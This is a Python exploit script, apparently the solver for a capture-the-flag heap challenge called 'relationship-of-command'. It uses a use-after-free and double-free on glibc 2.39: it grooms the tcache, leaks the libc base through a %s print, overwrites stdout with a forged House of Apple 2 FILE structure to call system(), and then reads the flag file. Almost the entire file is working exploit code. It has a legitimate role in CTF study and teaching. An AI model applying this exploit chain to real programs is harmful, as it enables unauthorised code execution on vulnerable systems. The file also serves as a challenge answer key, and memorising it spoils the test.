#!/usr/bin/env python3
"""Solver for relationship-of-command.

The menu never nulls `chunk` after `free`, giving a use-after-free / double-free
on glibc 2.39. We groom the tcache so a later allocation overlaps the
`main_command` object, leak libc through the `l` command (it prints the object's
pointers with `%s`), then forge stdout for a House of Apple 2 and run system().

Usage:
    python3 solve.py                 # local instance on 127.0.0.1:22027
    python3 solve.py HOST PORT       # remote instance
"""

import re
import sys
import time
from pathlib import Path

from pwncli import io_file

from pwn import ELF, context, p16, p64, remote

DISTRIB = Path(__file__).resolve().parent.parent / "distrib"

elf = ELF(str(DISTRIB / "main"))
libc = ELF(str(DISTRIB / "libc.so.6"))
context.binary = elf
context.log_level = "info"

HOST = sys.argv[1] if len(sys.argv) >= 3 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) >= 3 else 22027


def cmd(c):
    p.sendlineafter(b"cmd > ", c)


def malloc_chunk(sz, data=b""):
    p.sendlineafter(b"cmd > ", b"m" + p16(sz))
    p.sendlineafter(b"content > ", data)


def free_chunk():
    cmd(b"f")


def leak_objects():
    cmd(b"l")
    return p.recvline()


p = remote(HOST, PORT)

# Free chunks of several sizes into the tcache/unsorted bins so the next
# allocations land where we want them. `chunk` is never nulled, so each `f`
# frees the same pointer again (UAF), and a null first byte of the command
# input keeps the per-iteration 0x20 scratch chunk out of the way.
malloc_chunk(0x220, b"A" * 0x08)
cmd(b"\x00")
free_chunk()

malloc_chunk(0x460, b"B" * 0x08)
cmd(b"\x00")
free_chunk()

malloc_chunk(0x230, b"C" * 0x08)
malloc_chunk(0x1000, b"D" * 0x08)
free_chunk()  # the 0x1000 request overlaps the top chunk when freed

cmd(b"i")  # allocate the Command objects on top of our freed chunks
free_chunk()  # frees main_command while it is still referenced

# `l` prints input/output with %s; the output pointer leaks a libc address.
leaks = leak_objects()
libc.address = (
    int((leaks.split(b", ")[-1].split(b"> ")[-1][:-1])[::-1].hex(), 16) - 0x203D40
)
print("libc base:", hex(libc.address))
assert libc.address & 0xFFF == 0, "bad libc leak"

# Reclaim the overlapping chunk and point main_command->output at stdout so the
# next `w` writes our forged FILE struct over _IO_2_1_stdout_.
stdout = libc.sym["_IO_2_1_stdout_"]
malloc_chunk(0x220, p64(stdout) + p64(stdout - 0x20))

file = io_file.IO_FILE_plus_struct()
payload = file.house_of_apple2_execmd_when_do_IO_operation(
    stdout, libc.sym["_IO_wfile_jumps"], libc.sym["system"]
)
cmd(b"w")
time.sleep(0.2)
p.sendline(bytes(payload))  # triggers system() on the next stdout operation
time.sleep(0.3)

p.sendline(b"cat flag.txt")
out = p.recvall(timeout=3).decode(errors="replace")
match = re.search(r"CYBLTZ2026\{[^}]*\}", out)
print(match.group(0) if match else out.strip())
